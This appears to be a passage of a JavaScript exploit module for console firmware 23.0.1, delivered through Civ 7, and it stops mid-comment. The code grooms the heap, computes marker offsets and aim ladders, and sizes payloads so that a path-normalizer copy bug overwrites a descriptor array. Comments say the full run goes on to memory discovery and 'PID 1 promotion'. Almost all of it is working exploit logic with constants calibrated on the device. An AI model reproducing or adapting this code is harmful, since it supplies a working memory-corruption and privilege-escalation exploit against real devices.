// Start with the detailed wave summaries on, because every measurement run needs the
// state lines and forgetting to toggle them with controller Y loses the run. Controller Y
// still toggles them at runtime.
export const VERBOSE_LOGGING = false;

/*
 * Stream the payload's log to `npm run relay` on the PC. The relay is UDP fire-and-forget: if
 * the receiver is absent the payload carries on. `LOG_RELAY_HOST` is the dotted-quad of the
 * PC, and empty disables the relay. `--relay <pc-ip>` on send or persist bakes that address
 * into the payload, so this constant is only the fallback for a hand-built bundle. The port
 * has to match the receiver's.
 */
export const LOG_RELAY_HOST = "";
export const LOG_RELAY_PORT = 9027;

/*
 * The trigger delay the calibrated build runs with, in nanoseconds. It is the fallback when
 * the schedule is empty and the value the schedule ships armed with, so the two cannot drift.
 * Settled at zero: 400 us bought no extra alias, and 2000 us was rejected by `no-abort` on
 * every timed arm because the guards had finished before the trigger ran.
 */
export const DEFAULT_TRIGGER_DELAY_NS = 0;

/**
 * Cache floors for one attempt: the schedule entry, or the two constants when it is empty.
 * Pure on purpose: callers pass the fallbacks explicitly, so resolving twice on the same
 * object cannot return the value the first call wrote.
 */
export function resolveCacheFloors(schedule, attemptNumber, windowFallback, fieldFallback,
                                   clampLast = false) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return {window: windowFallback, field: fieldFallback};
    }

    const attempt = Math.max(1, attemptNumber || 1);
    let index = (attempt - 1) % entries.length;

    /* An escalating schedule keeps its last entry instead of cycling back to the cheap arm. */
    if (clampLast && attempt > entries.length) {
        index = entries.length - 1;
    }

    const entry = entries[index] || [];

    return {
        window: Number.isFinite(entry[0]) ? entry[0] : windowFallback,
        field: Number.isFinite(entry[1]) ? entry[1] : fieldFallback
    };
}

/**
 * The pin-phase arm for one attempt: base, no-dirty, no-bottleneck or neither.
 *
 * Pure on purpose: the schedule is a bench knob, and resolving it twice on the same object
 * cannot return the value the first call wrote. Unknown entries fall back to `base`.
 */
export function resolvePinPhase(schedule, attemptNumber, fallback = "base") {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const entry = entries[(attempt - 1) % entries.length];
    const known = ["base", "no-dirty", "no-bottleneck", "neither", "mini"];

    return known.includes(entry) ? entry : fallback;
}

/**
 * The path-slot arm for one attempt: `base` launches the four path slots, `dynamic` only
 * the slots that carry a real piece.
 *
 * Pure on purpose: the schedule is a bench knob, and resolving it twice on the same object
 * cannot return the value the first call wrote. Unknown entries fall back to `base`.
 */
export function resolvePathSparePhase(schedule, attemptNumber, fallback = "base") {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const entry = entries[(attempt - 1) % entries.length];
    const known = ["base", "dynamic"];

    return known.includes(entry) ? entry : fallback;
}

/**
 * Trigger delay for one attempt: the schedule entry, or the fallback when it is empty.
 *
 * Entries are nanoseconds, the unit `SLEEP` takes and the one `roleDelays` already uses.
 * The schedule cycles, unlike the cache floors: the ordering experiment compares arms from
 * the same session, so every attempt has to land on the next arm rather than stay on the
 * last one.
 */
export function resolveTriggerDelay(schedule, attemptNumber, fallback) {
    const entries = Array.isArray(schedule) ? schedule : [];

    if (!entries.length) {
        return fallback;
    }

    const attempt = Math.max(1, attemptNumber || 1);
    const candidate = entries[(attempt - 1) % entries.length];

    return Number.isSafeInteger(candidate) && candidate >= 0 ? candidate : fallback;
}

/**
 * The aim, derived from the pin cost. Kept as a fallback, not as a model.
 *
 * The sum 0x1B30 + 0x800 + 0x10 reproduces the calibrated 0x2340, and that is why it ships: it
 * has never produced another value on this build. It is not causal. The decrypted module shows
 * the distance between the copy buffer and the descriptor array is a page-level gap inside the
 * class allocator (`d = N*0x1000 + k*0x600 - c*0x330`), while the pin cost is a sum of chunk
 * bytes and the payload piece is a message size. Both decompose to 0x2340 by coincidence.
 * The wave will derive its aim from the guard dose instead; until that ships, this stays
 * because removing it would drop the only derivation in place.
 *
 * Returns null when either term is unusable, so the caller keeps the configured constant.
 */
export function deriveMarkerOffset(pinCost, slotSize) {
    if (!Number.isSafeInteger(pinCost) || pinCost <= 0) {
        return null;
    }

    if (!Number.isSafeInteger(slotSize) || slotSize <= 0) {
        return null;
    }

    return pinCost + slotSize + 0x10;
}

/*
 * The copy-buffer geometry of one wave, from the decrypted 23.0.1 module.
 *
 * The buffer is the 0x301 scratch of the path normalizer, so class 42: one page per slab and
 * five chunks of 0x330. The descriptor array is 0x5A0, class 51: 0x600 per chunk. Both come
 * from the same class allocator, whose page heap hands out a free run from its bottom up, so
 * every class-42 slab the wave holds before the trigger moves the buffer one page up. The two
 * distances measured on this build (0x2340 and 0x1340) both reproduce this law.
 */
export const COPY_CHUNK_BYTES = 0x330;
export const COPY_CHUNKS_PER_SLAB = 5;
export const PAGE_BYTES = 0x1000;

/*
 * The descriptor array is a 0x5A0 class-51 object: one 0x600 chunk of the same page heap,
 * ten entries of 0x90, three 0x30 ways per entry. A copy step writes 0x42 filler from the
 * buffer up to the marker and the 18-byte header at the marker, so the only question a
 * shot asks is whether that write interval reaches the array (T78.7, T78.8).
 */
export const ARRAY_CHUNK_BYTES = 0x600;
export const ARRAY_BYTES = 0x5A0;
export const HEADER_BYTES = 0x12;

/**
 * Where one copy step's write lands relative to the descriptor array.
 *
 * `distance` is the measured geometry (array address minus buffer address, from
 * `predictMarkerOffset`); `aim` is the marker offset the wave arms. The write covers
 * `[buffer, buffer + aim + header)`, so it is either entirely below the array, exactly on
 * its first header bytes, or it drags filler across it. A non-positive distance means the
 * buffer did not land below the array at all: the copy then moves away from it, which the
 * caller must treat as a miss, never as a hit.
 */
export function classifyShot({distance, aim, headerBytes = HEADER_BYTES}) {
    if (!Number.isSafeInteger(distance) || distance <= 0) {
        return "away";
    }

    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return "invalid";
    }

    if (aim === distance) {
        return "hit";
    }

    return aim + headerBytes <= distance ? "short" : "cross";
}

/**
 * Whether a dose can only fill whole pages of the run it lands in.
 *
 * The run below the array is the region the group release creates, and a dose is safe when
 * it carves **one page fewer than the run holds**: the buffer then takes a chunk of the
 * run's last page, so the distance is `0x1000 - chunkIndex * 0x330` whatever the run size
 * is, a larger run only pushes the aim short, and a smaller one cannot hold the dose at all
 * and sends the buffer outside the run. A dose that carves the whole run, or more, leaves
 * the buffer in a page the model does not place, which is why every measured aim above the
 * floor is a bet on the run size.
 */
export function isSafeDose({runPages, guardChunks}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0 ||
        !Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return false;
    }

    return Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) === runPages - 1;
}

/**
 * The marker offset a wave must arm for a given dose, or 0 when the dose cannot fit.
 *
 * `runPages` is the number of free pages in the run below the descriptor array; `guardChunks`
 * is the number of class-42 chunks live when the trigger allocates. Returns the distance from
 * the trigger's buffer to the start of the array, which is exactly the offset the 18-byte
 * header has to land on, and 0 when the slabs the dose needs would leave the run.
 */
export function predictMarkerOffset({runPages, guardChunks, arrayChunk = 0,
    pageBytes = PAGE_BYTES, chunkBytes = COPY_CHUNK_BYTES,
    arrayChunkBytes = ARRAY_CHUNK_BYTES}) {
    if (!Number.isSafeInteger(runPages) || runPages <= 0) {
        return 0;
    }

    if (!Number.isSafeInteger(guardChunks) || guardChunks < 0) {
        return 0;
    }

    if (!Number.isSafeInteger(arrayChunk) || arrayChunk < 0) {
        return 0;
    }

    const perSlab = Math.floor(pageBytes / chunkBytes);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const chunkIndex = guardChunks % perSlab;
    const distance = (runPages - carvedPages) * pageBytes + arrayChunk * arrayChunkBytes -
        chunkIndex * chunkBytes;

    return distance > 0 ? distance : 0;
}

/*
 * Run sizes the calibrated wave has been measured in: two pages twice, three pages seventeen
 * times, four pages once, over twenty attempts across two runs of ten. The wave cannot read its
 * run size, so a plan may only reason about sizes it has seen and must treat every other
 * reachable size as possible.
 */
export const OBSERVED_RUN_PAGES = [2, 3, 4];

/**
 * Whether a dose aimed at one run stays a harmless miss on every other run the wave reaches.
 *
 * `isSafeDose` only answers "does this dose carve one page fewer than its own run", which is the
 * rung's premise and nothing more. The hole that leaves is real and was measured: a ten-chunk
 * dose aimed at a three-page run carves two pages, so on a two-page run it carves the whole run
 * and the buffer no longer sits below the array at all. The aim then lands past the array and
 * the shot crosses it — a harmless miss is exactly what does *not* happen.
 *
 * A run a dose over-carves, a run whose distance is shorter than the aim, and a run whose slabs
 * leave the free block all disqualify the rung: the plan bets on the run size, so it may not
 * ship a dose that only works for one of them.
 */
export function isShotSafeAcrossRuns({aim, guardChunks, targetRunPages,
    runPageList = OBSERVED_RUN_PAGES, headerBytes = HEADER_BYTES}) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return {ok: false, reason: "no-aim", crossed: []};
    }

    const perSlab = Math.floor(PAGE_BYTES / COPY_CHUNK_BYTES);
    const carvedPages = Math.floor(guardChunks / perSlab);
    const crossed = [];

    for (const runPages of runPageList) {
        if (runPages === targetRunPages) {
            continue;
        }

        if (carvedPages >= runPages) {
            crossed.push(runPages);
            continue;
        }

        const distance = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (distance <= 0 || aim + headerBytes > distance) {
            crossed.push(runPages);
        }
    }

    if (crossed.length) {
        return {ok: false, reason: "crosses-run", crossed};
    }

    return {ok: true, reason: null, crossed: []};
}

/**
 * Every (guard count, aim) pair that can hit a run of `runPages` pages, smallest aim first.
 *
 * The payload cannot observe the run length, so it ships a list of these and lets the readback
 * say which one hit. A pair only reaches the run when the slabs it carves fit under the array;
 * an unreachable pair would land its buffer in another free block, so it is left out rather
 * than guessed at.
 */
export function planGuardLadder({runPages, maxGuards = 16}) {
    const rungs = [];

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const guardChunks = guardCount * 2;
        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (aim === 0) {
            continue;
        }

        rungs.push({runPages: runPages, guardCount: guardCount, guardChunks: guardChunks,
            carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB), aim: aim});
    }

    rungs.sort((left, right) => left.aim - right.aim);
    return rungs;
}

/**
 * The safe shot for every run size the wave can reach, most likely run first.
 *
 * A rung is a dose whose page count is one below the run it targets (`isSafeDose`), so its
 * aim is the shortest one that dose can produce and every other run size turns the shot
 * into a harmless miss. Among the doses that fit one run, the largest one wins: it leaves
 * the buffer highest in the run, which is the shortest blind write.
 *
 * `unreachable` names the run sizes no launchable dose can shoot safely. That list is the
 * measurement, not a failure: with four rename slots a three-page run has no safe shot, so
 * the wave either changes its composition or keeps betting on the run size.
 */
export function planSafeShots({maxRunPages = 4, maxGuards = 4, preference = null} = {}) {
    const order = Array.isArray(preference) && preference.length
        ? preference : [3, 2, 4, 1].filter(run => run <= maxRunPages);
    const crossRunList = OBSERVED_RUN_PAGES.filter(run => run <= maxRunPages);
    const best = new Map();

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const guardChunks = guardCount * 2;
        const runPages = Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB) + 1;

        if (runPages > maxRunPages || !isSafeDose({runPages: runPages, guardChunks: guardChunks})) {
            continue;
        }

        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (!aim) {
            continue;
        }

        if (!isShotSafeAcrossRuns({aim: aim, guardChunks: guardChunks,
            targetRunPages: runPages, runPageList: crossRunList}).ok) {
            continue;
        }

        const previous = best.get(runPages);

        if (previous && previous.aim <= aim) {
            continue;
        }

        best.set(runPages, {runPages: runPages, guardCount: guardCount, guardChunks: guardChunks,
            carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
            chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
    }

    const shots = [];
    const unreachable = [];

    for (const runPages of order) {
        const shot = best.get(runPages);

        if (shot) {
            shots.push(shot);
        } else {
            unreachable.push(runPages);
        }
    }

    return {shots: shots, unreachable: unreachable};
}

/*
 * The ladder's dose: all four rename slots, eight class-42 chunks.
 *
 * A smaller dose would carve less, but the wave needs those four slots to keep the gates it
 * reads (the trigger waits on slot 11 and the receive-margin gate reads guard1's span), so the
 * dose is whatever the composition can launch. Eight chunks also happens to be the dose whose
 * one-page case lands *past* the array: d(1) = -0x990, which is 0x3F0 bytes beyond the ten
 * descriptors. A six-chunk dose does not have that property: d(1) = -0x330 puts the buffer
 * inside the array, where the copy damages it while the readback reports a clean miss.
 */
var LADDER_GUARD_COUNT = 4;
var LADDER_MAX_RUN_PAGES = 4;
var LADDER_ATTEMPT_LIMIT = 4;
/*
 * Shorts a rung must read before the ladder climbs. Two is the measured minimum: one transient
 * `N=4` attempt was enough to make a one-short proof wrong (run 7, attempt 7 crossed).
 */
var LADDER_CONFIRM_SHORTS = 2;
/*
 * Hold the rung once a hit has been read, even after a short. The hit proves the run size; a
 * later short at the same aim means the layout moved or the attempt was unlucky, and the next
 * rung would be a cross on the proven run. Holding keeps the retry on the proven aim instead.
 * The cost is a stall if the run truly grew: the tested build is three pages, so the retry
 * stays on 0x1670. The ladder still climbs on a short when no rung has hit.
 */
var LADDER_HOLD_AFTER_HIT = true;

/**
 * How many consecutive proven shorts a rung needs before the ladder may climb.
 *
 * The proof a rung rests on is one attempt old, and the measured layout drifts between attempts:
 * run 7 saw `N=4` for a single attempt, and the climb that short triggered fired `0x2670` into a
 * layout that had already returned to `N=3`, which crossed the array. Requiring the same rung to
 * read short twice filters exactly that, so a transient excursion costs an attempt instead of an
 * array, and a real move costs one extra attempt before the climb.
 */
export function nextShotStreak({shorts = 0, verdict, needed = 1}) {
    if (verdict !== "short") {
        return {shorts: 0, confirmed: false};
    }

    const next = Math.max(0, Number(shorts) | 0) + 1;
    const target = Math.max(1, Number(needed) | 0);

    return {shorts: next, confirmed: next >= target};
}

/**
 * The aim ladder: one rung per run size, ascending, each fired only after the previous rung's
 * readback proved the write stopped below the array.
 *
 * Rung `k` targets run `k`, so its aim is that run's distance. Firing them in ascending order is
 * what makes each one safe: a total miss at `aim(k-1)` means the distance is larger than that
 * aim, which leaves run `k` as the smallest run still possible, and `aim(k)` is that run's own
 * distance. Nothing is assumed but the measured law, so a wrong guess costs a short write
 * instead of a crossing.
 *
 * A run whose distance is not positive is skipped, not guessed at: the one-page run puts the
 * buffer past the array at eight chunks, where it can neither be hit nor damaged.
 */
export function planAimLadder({guardCount = LADDER_GUARD_COUNT,
    maxRunPages = LADDER_MAX_RUN_PAGES} = {}) {
    const guards = Math.max(0, Number(guardCount) | 0);
    const guardChunks = guards * 2;
    const shots = [];

    for (let runPages = 1; runPages <= maxRunPages; runPages++) {
        const aim = predictMarkerOffset({runPages: runPages, guardChunks: guardChunks});

        if (aim > 0) {
            shots.push({runPages: runPages, guardCount: guards, guardChunks: guardChunks,
                carvedPages: Math.floor(guardChunks / COPY_CHUNKS_PER_SLAB),
                chunkIndex: guardChunks % COPY_CHUNKS_PER_SLAB, aim: aim});
        }
    }

    return shots;
}

/**
 * How many 0x800 messages one path has to span for a given aim.
 *
 * The marker and its header have to fit in the last piece, and the path has to be split
 * over at least two messages: the normalizer bug only fires on a multi-buffer path, so a
 * path that fits in one message never reaches the copy at all.
 */
export function payloadBytesForAim(aim, slotSize = 0x800, minimumPieces = 2) {
    if (!Number.isSafeInteger(aim) || aim <= 0) {
        return 0;
    }

    const required = aim + HEADER_BYTES + 1;
    const pieces = Math.max(minimumPieces, Math.ceil(required / slotSize));

    return pieces * slotSize;
}

/**
 * What the dose actually held when the copy started.
 *
 * A guard owns two 0x330 chunks only while its rename handler runs, so the dose is the number
 * of guards still in flight at the trigger's start. `roleTimings` measures each role's send
 * span against the trigger's start: a guard that starts after it never queued its rename, and
 * a guard that ends before it had already freed its chunks. Both under-deliver the aim without
 * failing any other gate, which is how a ten-chunk wave fired a ten-chunk aim with eight.
 */
export function describeDose({roleTimings, guardLabels, chunksPerGuard = 2}) {
    const labels = Array.isArray(guardLabels) ? guardLabels : [];
    const live = [];
    const late = [];
    const gone = [];
    const unknown = [];

    for (const label of labels) {
        const timing = roleTimings ? roleTimings[label] : null;

        if (!timing || !Number.isFinite(timing.relStartUs) || !Number.isFinite(timing.relEndUs)) {
            unknown.push({label, atUs: null});
            continue;
        }

        /*
         * The same boundary the `shape` gate uses: a guard is live when its send started
         * strictly before the trigger and had not returned. Equal ticks count as late, so the
         * log and the gate can never disagree about the same wave.
         */
        if (timing.relStartUs >= 0) {
            late.push({label, atUs: timing.relStartUs});
        } else if (timing.relEndUs <= 0) {
            gone.push({label, atUs: timing.relEndUs});
        } else {
            live.push(label);
        }
    }

    return {
        guardCount: labels.length,
        liveCount: live.length,
        chunks: live.length * chunksPerGuard,
        expectedChunks: labels.length * chunksPerGuard,
        live, late, gone, unknown
    };
}

/**
 * The slot plan for one safe shot: which roles carry path pieces, which carry a spare
 * one-byte descriptor, and which carry a rename.
 *
 * Guards come from the four rename-capable slots first, then from the path slots the
 * shorter payload no longer needs. The order of `guardRoles` is the priority order, so the
 * borrowed slots (which sit earlier in `workerRoles`) come first and get the shortest
 * delays. Returns null when the aim needs more path slots than exist or the dose needs more
 * rename slots than this composition can free.
 */
export function planShotComposition({guardCount, aim, pathSlots = [2, 3, 4, 5],
    renameSlots = [7, 8, 10, 11], slotSize = 0x800}) {
    const payloadBytes = payloadBytesForAim(aim, slotSize);

    if (!Number.isSafeInteger(guardCount) || guardCount <= 0 || !payloadBytes) {
        return null;
    }

    /*
     * Every rung launches the four rename slots, so the trigger always waits on slot 11 and the
     * receive-margin gate always has a guard1 span to measure. A dose below that count cannot
     * be launched without changing what the gates read, so it is refused here.
     */
    if (guardCount < renameSlots.length) {
        return null;
    }

    const pieces = payloadBytes / slotSize;
    const fragmentCount = pieces - 1;

    if (fragmentCount > pathSlots.length) {
        return null;
    }

    const free = pathSlots.slice(fragmentCount);
    const borrowed = Math.max(0, guardCount - renameSlots.length);

    if (borrowed > free.length) {
        return null;
    }

    const fragmentRoles = pathSlots.slice(0, fragmentCount);
    const borrowedRoles = free.slice(0, borrowed);
    const spareRoles = free.slice(borrowed);
    const guardRoles = borrowedRoles.concat(renameSlots);
    return {payloadBytes: payloadBytes, fragmentRoles: fragmentRoles,
        spareRoles: spareRoles, guardRoles: guardRoles, pieces: pieces};
}

/**
 * What one readback proves about the shot that just ran.
 *
 * `hit` is the alias. `short` is the only miss the plan may climb from: no primed
 * descriptor moved, so the write stopped below the array, which is the proof that the run
 * is at least the one the rung targeted. `cross` and `unreadable` both end the run: the
 * first wrote filler into the array, and the second cannot tell.
 */
export function classifyShotVerdict(readback) {
    const state = readback?.state;
    const miss = readback?.miss;

    if (state === "aliased") {
        return "hit";
    }

    if (state === "original" && miss === "total") {
        return "short";
    }

    if (state === "original" || state === "displaced") {
        return "cross";
    }

    return "unreadable";
}

/**
 * The next action for a shot plan after one readback.
 *
 * Only `short` advances: it is the one verdict that proves the array is intact and the aim
 * was below the distance. `hit` is done and `cross` or `unreadable` stop the session, so no
 * plan can fire a longer aim after a shot that may already have entered the array.
 */
export function advanceShotPlan({shots, index, verdict}) {
    const current = Array.isArray(shots) && Number.isInteger(index) ? shots[index] : null;

    if (!current) {
        return {action: "stop", index: index, reason: "shot-plan-exhausted"};
    }

    if (verdict === "hit") {
        return {action: "done", index: index, shot: current};
    }

    if (verdict !== "short") {
        return {action: "abort", index: index, shot: current, reason: verdict};
    }

    if (index + 1 >= shots.length) {
        return {action: "stop", index: index, shot: current, reason: "no-safe-rung-left"};
    }

    return {action: "advance", index: index + 1, shot: shots[index + 1]};
}

/**
 * Check that the guard list is one the wave can actually launch.
 *
 * The list drives three things at once: which packets carry a rename, which roles wait on the
 * group-release gate, and which one signals the trigger. A role outside the rename slots would
 * lose its own packet, a guard outside `workerRoles` would never run, and a delay list of the
 * wrong length would leave a guard without a delay. Returns `{ok: true}` or
 * `{ok: false, error: "..."}`, so the packet builder can fail the setup step instead of
 * shipping a wave that cannot place its buffer.
 */
export function validateGuardPlan({guardRoles, guardDelays, workerRoles,
    candidateReadInWave, candidateReadRole, fragmentRoles = [2, 3, 4, 5]}) {
    /*
     * A rename slot is any slot whose packet the guard loop owns at build time: the two
     * filler slots, the two guard slots, and whatever path slots the shorter payload frees
     * (configurePayload only writes the roles it is given, so a freed slot keeps its rename).
     */
    const renameSlots = [2, 3, 4, 5, 7, 8, 10, 11];

    if (!Array.isArray(guardRoles) || !guardRoles.length) {
        return {ok: false, error: "guard-roles-empty"};
    }

    if (Array.isArray(fragmentRoles)) {
        for (const role of guardRoles) {
            if (fragmentRoles.indexOf(role) >= 0) {
                return {ok: false, error: "guard-role-owns-path-piece:" + String(role)};
            }
        }
    }

    if (!Array.isArray(guardDelays) || guardDelays.length !== guardRoles.length) {
        return {ok: false, error: "guard-delays-length"};
    }

    if (new Set(guardRoles).size !== guardRoles.length) {
        return {ok: false, error: "guard-role-duplicate"};
    }

    for (let k = 0; k < guardRoles.length; k++) {
        const role = guardRoles[k];

        if (!Number.isInteger(role) || renameSlots.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-a-rename-slot:" + String(role)};
        }

        if (!Array.isArray(workerRoles) || workerRoles.indexOf(role) < 0) {
            return {ok: false, error: "guard-role-not-launched:" + String(role)};
        }

        if (k > 0 && !(guardDelays[k] > guardDelays[k - 1])) {
            return {ok: false, error: "guard-delays-not-ascending"};
        }
    }

    if (candidateReadInWave === true && guardRoles.indexOf(candidateReadRole) >= 0) {
        return {ok: false, error: "guard-role-owns-candidate-read:" + String(candidateReadRole)};
    }

    return {ok: true};
}


/**
 * Whether a readback ends the session instead of retiring the attempt.
 *
 * `displaced` is the only verdict that proves the marker landed inside the array, so it is the
 * only one where the next shot would repeat a write that already went too far. `original` is a
 * short landing the ladder expects, and `aliased` is the success. Returns a boolean so the
 * attempt loop reads as one condition.
 */
export function shouldStopOnDrift(readbackState, config) {
    return readbackState === "displaced" && config?.STOP_ON_DISPLACED_READBACK === true;
}

/**
 * Decide what one pin wave does with the cost it measured, and record that decision in `config`.
 *
 * The configured cost is a prior, not a fact: it belongs to the build, and a wave that measures
 * another one has met a different build rather than a bad wave. The first plausible reading
 * becomes a candidate; the next pin wave has to reproduce it exactly, because two independent
 * releases of the same object agreeing is a measurement and one reading can be a spike from
 * another allocation in the same window.
 *
 * Called only for the wave that creates the pin. Returns `{ok, learned, pending, measured,
 * prior, reference}`, where `ok` answers the `pin-cost` gate and `pending` says a first sample
 * was recorded. Mutating `config` is the whole point, so it is not pure; it needs no console,
 * which is why the rule lives here and not in the wave analysis.
 */
export function learnPinCost(config, measured) {
    const prior = config.PINNING_ALLOCATION_BYTES;
    const plausible = Number.isSafeInteger(measured) && measured > 0 &&
        measured <= config.MAX_PLAUSIBLE_PIN_BYTES;
    const result = {ok: measured === prior, learned: false, pending: false,
        measured: measured, prior: prior, reference: prior};

    if (result.ok || !plausible || config.PINNING_COST_LOCKED === true) {
        return result;
    }

    if (config.PINNING_COST_CANDIDATE === measured) {
        config.PINNING_ALLOCATION_BYTES = measured;
        config.PINNING_COST_LOCKED = true;
        result.ok = true;
        result.learned = true;
        result.reference = measured;

        return result;
    }

    config.PINNING_COST_CANDIDATE = measured;
    result.pending = true;

    return result;
}

/**
 * Build the config object a single attempt runs with. Every value below was
 * measured on firmware 23.0.1 with Civ 7 1.0.0, so another build needs its own
 * measurements before these numbers mean anything.
 */
export function createFspIdentityConfig({shot = null, attempt = 1, pathSparePhase = null} = {}) {
    // ----- Constants and configuration -----

    var SLOT_SIZE = 0x800;
    var WAVE_READ_SIZE = 0x10000;    // 64 KiB IStorage::Read per wave
    var DIRTY_FILE_SIZE = 0x700000;  // 7 MiB dirty write (1 MiB headroom under BC save cap)
    /*
     * Consecutive attempts whose alias readback came back `original` before the run stops.
     * The stop protects the heap: an attempt that misses keeps writing copy waves, and two
     * misses in a row has never recovered in any logged run with the drain off. Zero disables
     * the stop; any other non-positive or non-integer value falls back to two.
     *
     * Disabled for the calibration sweep, and only for it. The sweep's whole purpose is to
     * produce misses, one per aim, so a stop on misses would end the run before the aims that
     * carry the answer. The risk stays low because a miss is the safe outcome: the copy lands
     * in free heap, changes no tracked path, and the commit and the worker checks still gate
     * every wave. Restore it before any run that is meant to prove the exploit.
     *
     * Three is the production value, and the one this tree runs with. The paragraphs below
     * record why each bench arm turned the stop off.
     *
     * Six was the paired-bench budget: each pair spent one expected témoin miss before its
     * conditioned arm, so the benches needed room for whole failing pairs, not single misses.
     *
     * Zero again for the held-drain discriminator: every depth-3 arm is expected to read
     * `original` on the candidate's own entry, because the displaced regime is the thing
     * being measured. The guard would cut the arms on expected misses; BENCH_ATTEMPT_LIMIT
     * is the only bound on this run.
     *
     * Zero for the alias-rate bench too, for a different reason: the rate is the measurement,
     * and the guard truncates precisely the sessions with the worst rate. Three misses in a row
     * inside ten attempts is 12 % of sessions at a 75 % alias rate and 6 % at 80 %, so an armed
     * guard would measure a sample that is shorter and biased upward. A miss stays the safe
     * outcome (free heap, every gate still armed) and ten attempts of the production path is the
     * same work the retry loop already does, just reported instead of hidden.
     *
     * Back at three: the N-validation bench is closed (three boots, 35 attempts, the
     * excursion is rare and never persists), so the guard protects production runs again.
     *
     * Zero for the in-wave bench: a boot whose distance matches none of the three aims misses
     * by design, and the run exists to observe which distance the allocator serves, so a guard
     * would truncate the sample it is measuring.
     */
    var READBACK_FAILURE_ABORT_ATTEMPTS = 0;
    /*
     * Target for counter 3 at the moment of the alias readback, one entry per attempt, indexed
     * by (attempt - 1) % length. A negative entry means "do nothing for this attempt". An empty
     * schedule runs nothing, which is production.
     *
     * Why a target and not a read count: the dead zone is an absolute level of `before-alias`,
     * measured at 0x18000 and 0x20000 where twelve attempts across three boots all failed,
     * with `start` covarying, while every other level sat at 70 to 88 percent. A fixed read
     * count only lands on that band from one starting pool. Stating the level instead makes
     * the dose follow the state, whatever the boot, and makes two arms comparable: the same
     * target on a different heap asks for a different number of reads.
     *
     * The reads it takes are `freeBlocks - CONDITION_PIPELINE_BLOCKS - targetBlocks`, clamped
     * below by zero. That arithmetic is also the safety property: the request stays inside the
     * free pool by construction, so it cannot push `before-alias` past the target and cannot
     * exhaust the pool.
     *
     * Why this lever exists: the block pool behind counter 3 is what the alias competes with.
     * A read costs one block per distinct 0x4000 offset once the handle has paid its fixed
     * first-read cost, and the blocks stay held while the handle is open, so reading here
     * lowers c3 for the whole pin, candidate and copy phase. Measured on the console: one
     * storage holds at most 35 blocks, several storages add up, and closing returns every
     * block.
     *
     * Why the storage handle and not a fresh storage: the handle already exists and is held
     * from setup to cleanup, so the conditioning adds no heap object at all. A dedicated
     * storage would add a 0x600 array and move the layout that `d = 0x2340` depends on, which
     * would make any change in the readback unattributable.
     *
     * Why it must not exhaust the pool: a request larger than the free pool makes the pool
     * grow, and closing the handles does not undo the growth. The baseline went 0xb8000 to
     * 0x12c000 in one probe run and stayed there for the rest of the game session. The clamp
     * above keeps the request inside the pool, so a target of zero lands on zero instead of
     * going past it.
     *
     * The paired dead-band bench armed the schedule with [-1, 0]: one unconditioned témoin
     * attempt, then the same boot conditioned toward zero, alternating inside one session so
     * each pair shared a heap. The fresh-carve bench kept it empty too: the drain schedule
     * was that run's only manipulation, and conditioning reads would have inverted the copy
     * window the experiment needed pristine. Empty stays the production default.
     */
    var CONDITION_TARGET_SCHEDULE = [];
    /* Blocks one content-cache read covers. Counter 3 moves in these units. */
    var CACHE_BLOCK_BYTES = 0x4000;
    /*
     * Blocks the phases after the conditioning consume before the alias readback, measured on
     * the failing logs from the storage-open line to the before-alias line: pin 6, the 2 blocks
     * between the pin and the candidate, candidate 6, readback baselines 10.
     */
    var CONDITION_PIPELINE_BLOCKS = 24;
    /*
     * Blocks one held storage can carry. Measured: the single-storage sweep went linear up to
     * 30 reads and then flat at 35 blocks for 40 and 60, while two storages at 30 reads each
     * held 70. Above this the target simply is not reachable from one handle, and the probe
     * logs the shortfall rather than growing the pool to force it.
     */
    var CONDITION_MAX_BLOCKS_PER_STORAGE = 35;
    /*
     * Fixed part of a read burst through the storage handle, measured twice: 5 reads cost 10
     * blocks, 10 cost 15, 22 cost 27, 32 cost 37. The dose loop therefore charges 5 blocks
     * before the per-read cost, or every target lands 5 blocks low.
     */
    var CONDITION_READ_OVERHEAD_BLOCKS = 5;
    /*
     * "off" runs the full payload: alias, discovery and PID 1 promotion. Diagnostics stop
     * after the alias readback or before the PID writes.
     *
     * "alias" is the alias-rate bench: the readback is the only thing measured, and stopping
     * before memory discovery keeps the attempt from spending waves that would move the heap
     * the next attempt starts from. A run armed with it never reaches PID 1.
     *
     * Back at "off": the N-validation bench is closed, and no run meant to promote may
     * ship with a diagnostic stop armed.
     *
     * Armed to "alias" for the ladder bench: the readback is the whole measurement, and
     * stopping before discovery keeps the heap the next attempt starts from untouched. Revert
     * to "off" before any run meant to promote.
     */
    var BENCH_STOP_AFTER = "off";
    /*
     * Attempts a diagnostic run may spend. Six was a repeatability sample; a calibration run
     * needs one attempt per aim, and the reachable space needs fifteen to be covered. The
     * fresh-carve bench spent six: one neutral control, then five held arms.
     *
     * Four is the held-drain discriminator: one depth-1 témoin, then three depth-3 arms.
     *
     * Ten is the alias-rate bench: enough attempts for the rate to have a usable width in one
     * session, and the count the 75 to 85 % battery figure was measured over.
     *
     * Ten again for the N-validation bench: five attempts per aim on one boot, enough for
     * a clean miss pattern without wearing the session.
     *
     * Twelve after run 1 (logs/20261205-102531-297Z.log): the 0x1340 hit landed on attempt
     * 10, the last of the run, so the discriminator (the 0x2340 attempt right after a hit:
     * does the flipped distance persist?) never fired. Two more attempts give every hit
